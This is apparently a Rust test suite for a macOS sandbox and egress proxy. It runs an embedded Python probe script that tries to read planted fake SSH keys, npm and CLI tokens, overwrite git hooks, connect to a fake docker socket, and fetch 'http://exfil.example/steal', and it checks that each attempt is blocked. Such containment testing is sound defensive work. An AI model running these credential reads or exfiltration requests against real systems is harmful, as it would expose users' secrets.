//! Stage 3f whole-process containment tests (`ts-0316-hb`):
//! - Per-run HTTP/CONNECT egress proxy policy (allowlist, IP/loopback refusal, TLS SNI mismatch, dynamic allow,
//!   daemon-down 403, durable `egress.jsonl` log).
//! - Real macOS Seatbelt + Shim escape probes (unauthorized write, planted secret reads, CLI token read, git pointer
//!   & hook overwrite, direct public connect, unauthorized unix socket, blocked proxy host, plus positive controls for
//!   worktree writes, `TMPDIR`, and `git commit`).

#[cfg(target_os = "macos")]
use collide_core::guard_mode::GuardMode;
use collide_core::seatbelt::PROXY_PORT_PLACEHOLDER;
#[cfg(target_os = "macos")]
use collide_core::seatbelt::render_profile;
#[cfg(target_os = "macos")]
use collide_core::shim::ExitEnd;
#[cfg(target_os = "macos")]
use collide_host::daemon::DaemonPaths;
use collide_host::egress_proxy::{
    EgressConfig, EgressDecision, EgressOutcome, EgressProxy, HostDecision,
};
#[cfg(target_os = "macos")]
use collide_host::sandbox_plan::{PlanInputs, build, build_seatbelt_config};
use collide_host::shim::{ChildStdio, ContainmentSpec, ProxySpec, ShimSpec};
#[cfg(target_os = "macos")]
use collide_host::shim::{DaemonStart, Limits, Shim, files};
#[cfg(target_os = "macos")]
use collide_host::store::Store;
use std::collections::BTreeMap;
use std::fs;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::{Path, PathBuf};
#[cfg(target_os = "macos")]
use std::process::Command;
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::thread;
use std::time::{SystemTime, UNIX_EPOCH};

struct TempDir(PathBuf);

impl TempDir {
    fn new(tag: &str) -> Self {
        static COUNTER: AtomicUsize = AtomicUsize::new(0);
        let n = COUNTER.fetch_add(1, Ordering::Relaxed);
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .unwrap()
            .as_nanos();
        // Keep path short so Unix sockets stay well under 103 bytes on macOS.
        let path = PathBuf::from(format!("/tmp/c3f-{tag}-{}-{n}-{nanos}", std::process::id()));
        fs::create_dir_all(&path).unwrap();
        Self(collide_host::os::fs::canonicalize(&path).unwrap())
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn build_client_hello(hostname: &str) -> Vec<u8> {
    let name_bytes = hostname.as_bytes();
    let list_len = (1 + 2 + name_bytes.len()) as u16;
    let mut sni_ext = Vec::new();
    sni_ext.extend_from_slice(&0x0000u16.to_be_bytes());
    sni_ext.extend_from_slice(&(2 + list_len).to_be_bytes());
    sni_ext.extend_from_slice(&list_len.to_be_bytes());
    sni_ext.push(0x00);
    sni_ext.extend_from_slice(&(name_bytes.len() as u16).to_be_bytes());
    sni_ext.extend_from_slice(name_bytes);

    let mut hello_body = Vec::new();
    hello_body.extend_from_slice(&[0x03, 0x03]);
    hello_body.extend_from_slice(&[0u8; 32]);
    hello_body.push(0);
    hello_body.extend_from_slice(&2u16.to_be_bytes());
    hello_body.extend_from_slice(&[0x13, 0x01]);
    hello_body.push(1);
    hello_body.push(0);
    hello_body.extend_from_slice(&(sni_ext.len() as u16).to_be_bytes());
    hello_body.extend_from_slice(&sni_ext);

    let hs_len = hello_body.len();
    let mut handshake = vec![
        0x01,
        ((hs_len >> 16) & 0xff) as u8,
        ((hs_len >> 8) & 0xff) as u8,
        (hs_len & 0xff) as u8,
    ];
    handshake.extend_from_slice(&hello_body);

    let mut record = Vec::new();
    record.push(0x16);
    record.extend_from_slice(&[0x03, 0x01]);
    record.extend_from_slice(&(handshake.len() as u16).to_be_bytes());
    record.extend_from_slice(&handshake);
    record
}

fn send_raw(addr: std::net::SocketAddr, request: &[u8]) -> String {
    let mut stream = TcpStream::connect(addr).unwrap();
    stream.write_all(request).unwrap();
    let mut resp = Vec::new();
    let _ = stream.read_to_end(&mut resp);
    String::from_utf8_lossy(&resp).into_owned()
}

#[test]
fn shim_spec_round_trips_containment_and_proxy() {
    let spec = ShimSpec {
        program: PathBuf::from("/usr/bin/python3"),
        args: vec!["-c".into(), "print(1)".into()],
        env: BTreeMap::from([("PATH".into(), "/usr/bin:/bin".into())]),
        cwd: PathBuf::from("/tmp"),
        run_dir: PathBuf::from("/tmp/r1"),
        stdio: ChildStdio::Pipes,
        daemon: None,
        containment: Some(ContainmentSpec {
            profile: format!(
                "(version 1)\n(allow network-outbound (remote ip \"localhost:{PROXY_PORT_PLACEHOLDER}\"))\n"
            ),
            proxy: Some(ProxySpec {
                allowed_hosts: vec!["crates.io".into()],
                upstream_proxy: Some("127.0.0.1:8888".into()),
                log_path: Some(PathBuf::from("/tmp/r1/egress.jsonl")),
            }),
        }),
    };
    let round_tripped = ShimSpec::from_json(&spec.to_json()).unwrap();
    assert_eq!(round_tripped, spec);
}

#[test]
fn egress_proxy_enforces_allowlist_ip_loopback_sni_dynamic_allow_and_daemon_down() {
    let dir = TempDir::new("proxy");
    let log_path = dir.path().join("egress.jsonl");

    // Local fake HTTP server for allowed plain HTTP requests.
    let http_server = TcpListener::bind("127.0.0.1:0").unwrap();
    let http_addr = http_server.local_addr().unwrap();
    let http_thread = thread::spawn(move || {
        for _ in 0..2 {
            let Ok((mut s, _)) = http_server.accept() else {
                break;
            };
            let mut buf = [0u8; 1024];
            let _ = s.read(&mut buf);
            let _ = s.write_all(
                b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\nhello",
            );
        }
    });

    // Local fake TLS echo server for CONNECT tunnel verification.
    let tls_server = TcpListener::bind("127.0.0.1:0").unwrap();
    let tls_addr = tls_server.local_addr().unwrap();
    let tls_thread = thread::spawn(move || {
        // Expect 1 valid ClientHello forwarded (the mismatched one must be closed before reaching upstream!).
        let (mut s, _) = tls_server.accept().unwrap();
        let mut buf = [0u8; 512];
        let n = s.read(&mut buf).unwrap();
        assert!(n > 0);
        let _ = s.write_all(b"TUNNEL-OK");
    });

    let proxy = EgressProxy::start(EgressConfig {
        allowed_hosts: vec!["allowed.example".into()],
        upstream_proxy: None,
        log_path: Some(log_path.clone()),
        decider: Some(Arc::new(|host, _| {
            if host == "down.example" {
                HostDecision::DaemonDown
            } else {
                HostDecision::Deny("not on run.hosts".into())
            }
        })),
        test_target_map: BTreeMap::from([
            ("allowed.example".into(), http_addr),
            ("late.example".into(), http_addr),
            ("tls.example".into(), tls_addr),
        ]),
    })
    .unwrap();

    // 1. Allowed plain HTTP succeeds.
    let ok_resp = send_raw(
        proxy.addr(),
        b"GET http://allowed.example/ping HTTP/1.1\r\nHost: allowed.example\r\n\r\n",
    );
    assert!(ok_resp.starts_with("HTTP/1.1 200 OK"), "got: {ok_resp}");
    assert!(ok_resp.ends_with("hello"), "got: {ok_resp}");

    // 2. Unlisted host gets 403 naming host.
    let denied_resp = send_raw(
        proxy.addr(),
        b"CONNECT blocked.example:443 HTTP/1.1\r\nHost: blocked.example:443\r\n\r\n",
    );
    assert!(
        denied_resp.starts_with("HTTP/1.1 403 Forbidden"),
        "got: {denied_resp}"
    );
    assert!(
        denied_resp.contains("blocked.example"),
        "got: {denied_resp}"
    );

    // 3. IP literal and loopback targets get 403.
    let ip_resp = send_raw(
        proxy.addr(),
        b"CONNECT 1.1.1.1:443 HTTP/1.1\r\nHost: 1.1.1.1:443\r\n\r\n",
    );
    assert!(
        ip_resp.starts_with("HTTP/1.1 403 Forbidden"),
        "got: {ip_resp}"
    );
    assert!(ip_resp.contains("IP literal"), "got: {ip_resp}");

    let lo_resp = send_raw(
        proxy.addr(),
        b"CONNECT localhost:8080 HTTP/1.1\r\nHost: localhost:8080\r\n\r\n",
    );
    assert!(
        lo_resp.starts_with("HTTP/1.1 403 Forbidden"),
        "got: {lo_resp}"
    );
    assert!(lo_resp.contains("loopback"), "got: {lo_resp}");

    // 4. Daemon-down decider returns 403 naming Collide not answering.
    let down_resp = send_raw(
        proxy.addr(),
        b"CONNECT down.example:443 HTTP/1.1\r\nHost: down.example:443\r\n\r\n",
    );
    assert!(
        down_resp.starts_with("HTTP/1.1 403 Forbidden"),
        "got: {down_resp}"
    );
    assert!(down_resp.contains("not answering"), "got: {down_resp}");

    // 5. Dynamic allow_host lets a previously unlisted host connect.
    proxy.allow_host("late.example");
    let late_resp = send_raw(
        proxy.addr(),
        b"GET http://late.example/ok HTTP/1.1\r\nHost: late.example\r\n\r\n",
    );
    assert!(late_resp.starts_with("HTTP/1.1 200 OK"), "got: {late_resp}");

    // 6. CONNECT with SNI mismatch is closed immediately before forwarding.
    proxy.allow_host("tls.example");
    {
        let mut s = TcpStream::connect(proxy.addr()).unwrap();
        s.write_all(b"CONNECT tls.example:443 HTTP/1.1\r\nHost: tls.example:443\r\n\r\n")
            .unwrap();
        let mut hdr = [0u8; 128];
        let n = s.read(&mut hdr).unwrap();
        assert!(String::from_utf8_lossy(&hdr[..n]).starts_with("HTTP/1.1 200"));
        s.write_all(&build_client_hello("evil.example")).unwrap();
        let mut reply = Vec::new();
        let _ = s.read_to_end(&mut reply);
        assert!(
            reply.is_empty(),
            "SNI mismatch must close tunnel with no upstream reply"
        );
    }

    // 7. CONNECT with matching SNI succeeds end-to-end.
    {
        let mut s = TcpStream::connect(proxy.addr()).unwrap();
        s.write_all(b"CONNECT tls.example:443 HTTP/1.1\r\nHost: tls.example:443\r\n\r\n")
            .unwrap();
        let mut hdr = [0u8; 128];
        let n = s.read(&mut hdr).unwrap();
        assert!(String::from_utf8_lossy(&hdr[..n]).starts_with("HTTP/1.1 200"));
        s.write_all(&build_client_hello("tls.example")).unwrap();
        let mut reply = Vec::new();
        let _ = s.read_to_end(&mut reply);
        assert_eq!(reply, b"TUNNEL-OK");
    }

    let decisions = proxy.decisions();
    assert!(
        decisions
            .iter()
            .any(|d| d.host == "blocked.example"
                && matches!(d.outcome, EgressOutcome::Denied { .. }))
    );
    assert!(
        decisions
            .iter()
            .any(|d| d.host == "down.example"
                && matches!(d.outcome, EgressOutcome::DaemonDown { .. }))
    );
    assert!(decisions.iter().any(|d| d.host == "tls.example"
        && matches!(&d.outcome, EgressOutcome::SniMismatch { sni } if sni == "evil.example")));
    assert!(
        decisions
            .iter()
            .any(|d| d.host == "tls.example" && matches!(d.outcome, EgressOutcome::Allowed))
    );

    // Durable JSONL log contains every decision.
    let log_text = fs::read_to_string(&log_path).unwrap();
    let parsed: Vec<EgressDecision> = log_text
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    assert_eq!(parsed.len(), decisions.len());

    proxy.shutdown();
    http_thread.join().unwrap();
    tls_thread.join().unwrap();
}

#[cfg(target_os = "macos")]
#[test]
fn macos_seatbelt_and_proxy_block_escape_probes_and_allow_worktree_git_commit() {
    let root = TempDir::new("sb");
    let repo = root.path().join("repo");
    let worktree = root.path().join("work/wt-1");
    let outside = root.path().join("outside");
    let home = root.path().join("home");
    let data_dir = root.path().join("data");
    let run_dir = data_dir.join("runs/r1");
    let run_temp = root.path().join("run-tmp");
    let token_file = data_dir.join("cli.token");
    let daemon_socket = data_dir.join("d.sock");

    for d in [&repo, &outside, &home, &data_dir, &run_dir, &run_temp] {
        fs::create_dir_all(d).unwrap();
    }
    fs::create_dir_all(home.join(".ssh")).unwrap();
    fs::create_dir_all(home.join(".codex")).unwrap();
    fs::write(home.join(".ssh/id_rsa"), "FAKE-SSH-KEY").unwrap();
    fs::write(home.join(".npmrc"), "//registry/:_authToken=FAKE").unwrap();
    fs::write(home.join(".codex/auth.json"), "{\"token\":\"FAKE\"}").unwrap();
    fs::write(&token_file, "OWNER-SECRET-TOKEN").unwrap();
    // Create a fake unix socket outside daemon_socket (simulating docker.sock / ssh-agent).
    let fake_sock = root.path().join("fake-docker.sock");
    let _sock_listener = collide_host::os::net::UnixListener::bind(&fake_sock).unwrap();

    // Initialize a real git repo + linked worktree.
    let git = |cwd: &Path, args: &[&str]| {
        let out = Command::new("git")
            .current_dir(cwd)
            .args(args)
            .env("GIT_AUTHOR_NAME", "Test")
            .env("GIT_AUTHOR_EMAIL", "test@example.com")
            .env("GIT_COMMITTER_NAME", "Test")
            .env("GIT_COMMITTER_EMAIL", "test@example.com")
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "git {:?} failed: {}",
            args,
            String::from_utf8_lossy(&out.stderr)
        );
    };
    git(&repo, &["init", "-b", "main"]);
    fs::write(repo.join("README.md"), "init\n").unwrap();
    git(&repo, &["add", "README.md"]);
    git(&repo, &["commit", "-m", "init"]);
    git(
        &repo,
        &[
            "worktree",
            "add",
            "-b",
            "collide/r1",
            worktree.to_str().unwrap(),
            "main",
        ],
    );

    let worktree_git_dir = repo.join(".git/worktrees/wt-1");
    let plan = build(&PlanInputs {
        mode: GuardMode::Contained,
        worktree: &worktree,
        worktree_git_dir: &worktree_git_dir,
        run_temp: &run_temp,
        toolchain_cache: None,
        write_paths: &[],
        hosts: &[],
        guard_hook: Path::new("/usr/bin/true"),
        daemon_socket: &daemon_socket,
        home: &home,
        data_dir: &data_dir,
        workspaces_dir: &root.path().join("work"),
        run_dir: &run_dir,
        token_file: &token_file,
    })
    .unwrap();

    let sb_config = build_seatbelt_config(plan, Some(0), false).unwrap();
    let profile = render_profile(&sb_config).unwrap();

    // Probe script executed inside Seatbelt + EgressProxy via `collide shim`.
    let script = r#"
import errno, os, socket, subprocess, sys, urllib.request, urllib.error

worktree = os.environ["PROBE_WORKTREE"]
outside = os.environ["PROBE_OUTSIDE"]
home = os.environ["HOME"]
token = os.environ["PROBE_TOKEN"]
git_dir = os.environ["PROBE_GIT_DIR"]
wt_git_dir = os.environ["PROBE_WT_GIT_DIR"]
fake_sock = os.environ["PROBE_FAKE_SOCK"]

def expect_eperm(label, fn):
    try:
        fn()
    except PermissionError as e:
        assert e.errno in (errno.EPERM, errno.EACCES), f"{label}: unexpected errno {e.errno}"
        print(f"DENIED:{label}")
        return
    except OSError as e:
        assert e.errno in (errno.EPERM, errno.EACCES), f"{label}: unexpected OSError {e}"
        print(f"DENIED:{label}")
        return
    raise AssertionError(f"{label} unexpectedly succeeded!")

# 1. Write outside worktree & TMPDIR -> EPERM
expect_eperm("write_outside", lambda: open(os.path.join(outside, "pwn.txt"), "w").write("x"))

# 2. Read planted secrets & CLI token -> EPERM
expect_eperm("read_ssh", lambda: open(os.path.join(home, ".ssh/id_rsa")).read())
expect_eperm("read_npmrc", lambda: open(os.path.join(home, ".npmrc")).read())
expect_eperm("read_codex", lambda: open(os.path.join(home, ".codex/auth.json")).read())
expect_eperm("read_token", lambda: open(token).read())

# 3. Overwrite git pointer / config / hooks -> EPERM
expect_eperm("write_wt_dotgit", lambda: open(os.path.join(worktree, ".git"), "a").write("x"))
expect_eperm("write_git_config", lambda: open(os.path.join(git_dir, "config"), "a").write("x"))
expect_eperm("write_git_hook", lambda: open(os.path.join(git_dir, "hooks/pre-commit"), "w").write("x"))
expect_eperm("write_commondir", lambda: open(os.path.join(wt_git_dir, "commondir"), "a").write("x"))
expect_eperm("write_gitdir", lambda: open(os.path.join(wt_git_dir, "gitdir"), "a").write("x"))

# 4. Direct public TCP connect -> EPERM
def direct_tcp():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(2.0)
    try:
        s.connect(("1.1.1.1", 443))
    finally:
        s.close()
expect_eperm("direct_tcp", direct_tcp)

# 5. Unauthorized unix socket (fake docker.sock) -> EPERM
def unix_connect():
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    try:
        s.connect(fake_sock)
    finally:
        s.close()
expect_eperm("fake_docker_sock", unix_connect)

# 6. Proxy request to unlisted host -> 403 Forbidden from Collide egress proxy
try:
    urllib.request.urlopen("http://exfil.example/steal", timeout=5)
    raise AssertionError("proxy unexpectedly allowed exfil.example")
except urllib.error.HTTPError as e:
    assert e.code == 403, f"expected 403, got {e.code}"
    body = e.read().decode()
    assert "exfil.example" in body, f"body missing host: {body}"
    print("PROXY_403:exfil.example")

# 7. Positive controls: write in worktree, write in run_temp, and git commit in linked worktree!
with open(os.path.join(worktree, "hello.txt"), "w") as f:
    f.write("contained work\n")
with open(os.path.join(os.environ["PROBE_RUN_TEMP"], "scratch.txt"), "w") as f:
    f.write("ok\n")
subprocess.run(["git", "add", "hello.txt"], cwd=worktree, check=True)
subprocess.run(["git", "commit", "-m", "contained commit"], cwd=worktree, check=True)
print("POSITIVE:ALL_OK")
"#;

    let spec = ShimSpec {
        program: PathBuf::from("/usr/bin/python3"),
        args: vec!["-u".into(), "-c".into(), script.into()],
        env: BTreeMap::from([
            ("PATH".into(), "/usr/bin:/bin:/opt/homebrew/bin".into()),
            ("HOME".into(), home.to_string_lossy().into_owned()),
            ("TMPDIR".into(), run_temp.to_string_lossy().into_owned()),
            ("GIT_AUTHOR_NAME".into(), "Test".into()),
            ("GIT_AUTHOR_EMAIL".into(), "test@example.com".into()),
            ("GIT_COMMITTER_NAME".into(), "Test".into()),
            ("GIT_COMMITTER_EMAIL".into(), "test@example.com".into()),
            (
                "PROBE_WORKTREE".into(),
                worktree.to_string_lossy().into_owned(),
            ),
            (
                "PROBE_RUN_TEMP".into(),
                run_temp.to_string_lossy().into_owned(),
            ),
            (
                "PROBE_OUTSIDE".into(),
                outside.to_string_lossy().into_owned(),
            ),
            (
                "PROBE_TOKEN".into(),
                token_file.to_string_lossy().into_owned(),
            ),
            (
                "PROBE_GIT_DIR".into(),
                repo.join(".git").to_string_lossy().into_owned(),
            ),
            (
                "PROBE_WT_GIT_DIR".into(),
                worktree_git_dir.to_string_lossy().into_owned(),
            ),
            (
                "PROBE_FAKE_SOCK".into(),
                fake_sock.to_string_lossy().into_owned(),
            ),
        ]),
        cwd: worktree.clone(),
        run_dir: run_dir.clone(),
        stdio: ChildStdio::Pipes,
        daemon: None,
        containment: Some(ContainmentSpec {
            profile,
            proxy: Some(ProxySpec {
                allowed_hosts: vec!["crates.io".into()],
                upstream_proxy: None,
                log_path: None,
            }),
        }),
    };

    let shim = Shim::start(&spec, Limits::default()).unwrap();
    assert!(shim.proxy_port().is_some());
    let outcome = shim.finish().unwrap();
    let stdout = fs::read_to_string(run_dir.join(files::STDOUT_LOG)).unwrap_or_default();
    let stderr = fs::read_to_string(run_dir.join(files::STDERR_LOG)).unwrap_or_default();
    assert_eq!(
        outcome.keeper.record().end,
        ExitEnd::Exited { code: 0 },
        "probe child failed!\nstdout:\n{stdout}\nstderr:\n{stderr}"
    );
    assert!(stdout.contains("DENIED:write_outside"), "stdout:\n{stdout}");
    assert!(stdout.contains("DENIED:read_ssh"), "stdout:\n{stdout}");
    assert!(stdout.contains("DENIED:read_token"), "stdout:\n{stdout}");
    assert!(
        stdout.contains("DENIED:write_wt_dotgit"),
        "stdout:\n{stdout}"
    );
    assert!(
        stdout.contains("DENIED:write_git_hook"),
        "stdout:\n{stdout}"
    );
    assert!(stdout.contains("DENIED:direct_tcp"), "stdout:\n{stdout}");
    assert!(
        stdout.contains("DENIED:fake_docker_sock"),
        "stdout:\n{stdout}"
    );
    assert!(
        stdout.contains("PROXY_403:exfil.example"),
        "stdout:\n{stdout}"
    );
    assert!(stdout.contains("POSITIVE:ALL_OK"), "stdout:\n{stdout}");

    // Confirm durable egress.jsonl recorded the blocked exfil attempt.
    let egress_log = fs::read_to_string(run_dir.join(files::EGRESS_LOG)).unwrap();
    assert!(
        egress_log.contains("exfil.example"),
        "egress.jsonl:\n{egress_log}"
    );
    assert!(egress_log.contains("denied"), "egress.jsonl:\n{egress_log}");
}

/// The daemon of `root`, killed when dropped. It is returned once its socket takes a connection.
#[cfg(target_os = "macos")]
struct DaemonChild(std::process::Child);

#[cfg(target_os = "macos")]
impl DaemonChild {
    fn start(root: &Path) -> DaemonChild {
        use std::os::unix::fs::PermissionsExt;
        // A login shell that only runs the capture command, so the person's own shell never runs.
        let shell = root.join("fake-shell");
        fs::write(&shell, "#!/bin/sh\neval \"$4\"\n").unwrap();
        fs::set_permissions(&shell, fs::Permissions::from_mode(0o755)).unwrap();
        let child = Command::new(env!("CARGO_BIN_EXE_collide-daemon"))
            .env_clear()
            .env("PATH", "/usr/bin:/bin")
            .env("HOME", root)
            .env("SHELL", &shell)
            .env("COLLIDE_DAEMON_ROOT", root)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap();
        let daemon = DaemonChild(child);
        let socket = DaemonPaths::under(root).socket;
        wait_until("the daemon answers", || {
            std::os::unix::net::UnixStream::connect(&socket).is_ok()
        });
        daemon
    }
}

#[cfg(target_os = "macos")]
impl Drop for DaemonChild {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

#[cfg(target_os = "macos")]
fn wait_until(what: &str, done: impl Fn() -> bool) {
    let until = std::time::Instant::now() + std::time::Duration::from_secs(20);
    while !done() {
        assert!(std::time::Instant::now() < until, "timed out: {what}");
        thread::sleep(std::time::Duration::from_millis(20));
    }
}

#[cfg(target_os = "macos")]
#[test]
fn decisions_made_while_the_daemon_is_down_are_recorded_once_on_its_return() {
    let root = TempDir::new("down");
    let paths = DaemonPaths::under(root.path());
    let run_dir = paths.runs_dir.join("r1/work");
    fs::create_dir_all(&run_dir).unwrap();
    let go = root.path().join("go");

    // The person's own proxy, which the run's proxy goes through, so an allowed host needs no name lookup.
    let upstream = TcpListener::bind("127.0.0.1:0").unwrap();
    let upstream_url = format!("http://{}", upstream.local_addr().unwrap());
    thread::spawn(move || {
        for stream in upstream.incoming() {
            let mut stream = stream.unwrap();
            let mut buf = [0u8; 4096];
            let _ = stream.read(&mut buf);
            let _ = stream.write_all(b"HTTP/1.1 200 OK\r\n\r\n");
            let _ = stream.read(&mut buf);
            let _ = stream.write_all(
                b"HTTP/1.1 200 OK\r\nContent-Length: 5\r\nConnection: close\r\n\r\nhello",
            );
        }
    });

    let script = r#"
import os, socket, sys, time
port = int(os.environ["HTTP_PROXY"].rsplit(":", 1)[1].strip("/"))
def get(host):
    s = socket.create_connection(("127.0.0.1", port), timeout=10)
    s.sendall(f"GET http://{host}/secret/path?token=abc HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
    data = b""
    while chunk := s.recv(4096):
        data += chunk
    print(host, data.decode().replace("\r\n", " "), flush=True)
get("first.example")
while not os.path.exists(sys.argv[1]):
    time.sleep(0.02)
get("allowed.example")
get("second.example")
"#;
    let spec = ShimSpec {
        program: PathBuf::from("/usr/bin/python3"),
        args: vec![
            "-c".into(),
            script.into(),
            go.to_string_lossy().into_owned(),
        ],
        env: BTreeMap::from([("PATH".to_string(), "/usr/bin:/bin".to_string())]),
        cwd: root.path().to_path_buf(),
        run_dir: run_dir.clone(),
        stdio: ChildStdio::Pipes,
        daemon: Some(DaemonStart {
            exe: PathBuf::from("/nonexistent/collide-daemon"),
            env: BTreeMap::from([(
                "COLLIDE_DAEMON_ROOT".to_string(),
                root.path().to_string_lossy().into_owned(),
            )]),
        }),
        containment: Some(ContainmentSpec {
            profile: "(version 1)\n(allow default)\n".to_string(),
            proxy: Some(ProxySpec {
                allowed_hosts: vec!["allowed.example".to_string()],
                upstream_proxy: Some(upstream_url),
                log_path: None,
            }),
        }),
    };

    let daemon = DaemonChild::start(root.path());
    let shim = Shim::start(&spec, Limits::default()).unwrap();
    let log = run_dir.join(files::EGRESS_LOG);
    wait_until("the first decision", || {
        fs::read_to_string(&log).is_ok_and(|text| text.ends_with('\n'))
    });

    drop(daemon);
    fs::write(&go, "").unwrap();
    let outcome = shim.finish().unwrap();
    let stdout = fs::read_to_string(run_dir.join(files::STDOUT_LOG)).unwrap_or_default();
    let stderr = fs::read_to_string(run_dir.join(files::STDERR_LOG)).unwrap_or_default();
    assert_eq!(
        outcome.keeper.record().end,
        ExitEnd::Exited { code: 0 },
        "{stdout}\n{stderr}"
    );
    let line = |host: &str| {
        stdout
            .lines()
            .find(|line| line.starts_with(host))
            .unwrap_or_else(|| panic!("no answer for {host}:\n{stdout}"))
    };
    assert!(!line("first.example").contains("not answering"));
    assert!(line("allowed.example").contains("200 OK"));
    assert!(line("second.example").contains("403"));
    assert!(line("second.example").contains("Collide is not answering"));

    // The daemon records on its return, and a second restart adds nothing.
    for _ in 0..2 {
        drop(DaemonChild::start(root.path()));
        let recorded = Store::open(&paths.store_dir)
            .unwrap()
            .egress_decisions("r1")
            .unwrap();
        let hosts: Vec<_> = recorded
            .iter()
            .map(|e| (e.host.as_str(), e.allowed))
            .collect();
        assert_eq!(
            hosts,
            [
                ("first.example", false),
                ("allowed.example", true),
                ("second.example", false),
            ]
        );
        assert!(recorded.iter().all(|e| !e.reason.contains("secret")));
    }
}
